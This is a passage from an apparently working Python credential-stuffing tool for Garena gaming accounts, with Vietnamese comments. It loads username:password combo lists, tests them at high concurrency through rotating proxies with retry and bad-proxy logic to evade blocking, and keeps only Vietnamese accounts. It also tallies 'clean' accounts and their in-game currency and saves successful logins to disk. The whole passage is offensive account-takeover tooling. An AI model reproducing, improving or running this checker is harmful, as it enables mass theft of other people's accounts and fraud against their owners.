                                        a, b = left.split(':', 1)
                                        _existing_combos.add(f"{a.strip()}:{b.strip()}")
                                    elif len(p) >= 2:
                                        _existing_combos.add(f"{p[0].strip()}:{p[1].strip()}")
                                elif ':' in line:
                                    p = line.split(':', 1)
                                    _existing_combos.add(f"{p[0].strip()}:{p[1].strip()}")
                    except Exception:
                        pass
        original_size = len(combos)
        combos = [(u, p) for (u, p) in combos if f"{u}:{p}" not in _existing_combos]
        filtered = original_size - len(combos)
        if filtered > 0:
            print(_c(C.GREEN, f"Đã lọc bỏ {filtered} acc đã tồn tại trong res/"))
        
        total = len(combos)
        if total == 0:
            print(_c(C.RED, "Không còn acc nào mới để check."))
            return
        # ───────────────────────────────────────────────────────────────────────

        effective_threads = _compute_bulk_threads(threads)
        print(f"Loaded {total} combos | threads={threads} | active={effective_threads}")
        if threads > 500:
            print(_c(C.YELLOW, f"  [!] threads={threads} qua cao co the gay 'WinError 10048' (Windows het port). Khuyen dung <= 500."))
        elif effective_threads < threads:
            print(_c(C.YELLOW, f"  [!] Giam concurrency thuc te xuong {effective_threads} de on dinh CPM va tranh nghen proxy/socket."))

        hits_lock = threading.Lock()
        _stats = {
            'done': 0, 'total': total, 'hits': 0, 'invalid': 0, 'error': 0,
            'white_hits': 0, 'white_shells': 0,
        }
        _started_at = time.time()
        _QUIET_BULK = True

        # MISS result=101/105/174 = tai khoan khong phai Garena -> bo qua ERR
        _SKIP_MISS = ('result=101', 'result=105', 'result=174')

        def _worker(entry):
            idx, acc, pw = entry
            acc_idx = idx - 1
            r = {"account": acc, "password": pw, "status": "ERROR", "detail": "worker_not_run"}
            best_hit = None

            # check_login đã tự drop proxy + retry; worker thêm vòng dự phòng
            max_attempts = 3 if _proxy_list else 1
            for attempt in range(max_attempts):
                if _proxy_list:
                    proxy = _proxy_fallback_for_account(acc_idx, attempt) or _next_proxy()
                else:
                    proxy = None

                r = check_login(acc, pw, fetch_info=True, proxy=proxy, acc_idx=acc_idx)
                detail = r.get('detail', '') or ''
                is_skip_miss = (
                    r.get('status') == 'MISS' and
                    any(code in detail for code in _SKIP_MISS)
                )

                proxy_failed = (
                    r.get('status') in ('PROXY_FAIL', 'TIMEOUT', 'ERROR', 'CAPTCHA') or
                    _is_proxy_error(detail) or
                    _is_port_exhaustion(detail)
                )
                # fetch thiếu → loại proxy + retry
                info_proxy_bad = bool(_proxy_list) and (
                    _needs_info_recheck(r) or r.get('_info_fetch_incomplete')
                )
                if r.get('status') == 'HIT':
                    if best_hit is None:
                        best_hit = dict(r)
                    else:
                        best_hit = _merge_hit_prefer(best_hit, r)

                if (proxy_failed or info_proxy_bad) and _proxy_list:
                    reason = detail or r.get('status', '')
                    if info_proxy_bad:
                        reason = 'info_fetch_incomplete_or_all_no_blocked'
                    if proxy:
                        _mark_proxy_bad(proxy, reason)
                    if attempt < max_attempts - 1:
                        time.sleep(0.4 * (attempt + 1))
                        continue
                break

            # Ưu tiên HIT đã merge đủ field nhất
            if best_hit:
                if r.get('status') != 'HIT':
                    r = best_hit
                else:
                    r = _merge_hit_prefer(best_hit, r)
            is_skip_miss = (
                r.get('status') == 'MISS' and
                any(code in (r.get('detail') or '') for code in _SKIP_MISS)
            )

            # Non-VN: bỏ hoàn toàn — không đếm HIT, không save, không log riêng
            is_non_vn = (
                r.get('status') == 'HIT'
                and not _is_vietnam_result(r)
            )

            with hits_lock:
                _stats['done'] += 1
                if is_non_vn:
                    pass  # chỉ tăng done (progress), không cộng HIT/DIE/ERR
                elif r['status'] == 'HIT':
                    _stats['hits'] += 1
                    if _derive_tinh_trang(r) == 'Acc Trắng':
                        _stats['white_hits'] += 1
                        try:
                            _stats['white_shells'] += int(r.get('shells', 0) or 0)
                        except Exception:
                            pass
                elif r['status'] == 'INVALID':
                    _stats['invalid'] += 1
                elif not is_skip_miss and r['status'] in ('ERROR', 'TIMEOUT', 'MISS', 'PROXY_FAIL', 'CAPTCHA'):
                    _stats['error'] += 1
                snap = dict(_stats)
            with _print_lock:
                _print_bulk_status(snap, _started_at)
            if not is_non_vn:
                _save_result(r)

        try:
            with ThreadPoolExecutor(max_workers=effective_threads) as ex:
                ex.map(_worker, ((i + 1, a, p) for i, (a, p) in enumerate(combos)))
        finally:
            _QUIET_BULK = False

        hits_total = _stats['hits']
        white_hits_total = _stats.get('white_hits', 0)
        white_shells_total = _stats.get('white_shells', 0)
        print()
        print(_c(C.CYAN + C.BOLD, f"\n{'═'*50}"))
        print(_c(C.GREEN + C.BOLD, f"  ✔  DONE: {hits_total} HIT / {total} accounts  →  res/"))
        print(_c(C.YELLOW + C.BOLD, f"  ✔  ACC TRẮNG: {white_hits_total} | TỔNG SÒ ACC TRẮNG: {white_shells_total}"))
        print(_c(C.CYAN + C.BOLD, f"{'═'*50}"))
        return

    # Single check mode
    if len(args) < 2:
        print("Usage: python garena.py <account> <password>")
        print("       python garena.py <combo_file.txt> [threads] [proxy.txt]")
        print("       python garena.py --test-login")
        print("  threads default = 5")
        return
    account  = args[0]
    password = args[1]
    print(f"Checking {account}")
    r = check_login(account, password, fetch_info=True)
    # force_box: luôn in HIT box + CHI TIẾT (kể cả non-VN / fetch thiếu)
    _print_result(r, verbose=True, force_box=True)
    _save_result(r)
    if r["status"] == "HIT":
        print(_c(C.GREEN, "  -> saved to res/"))

if __name__ == "__main__":
    main()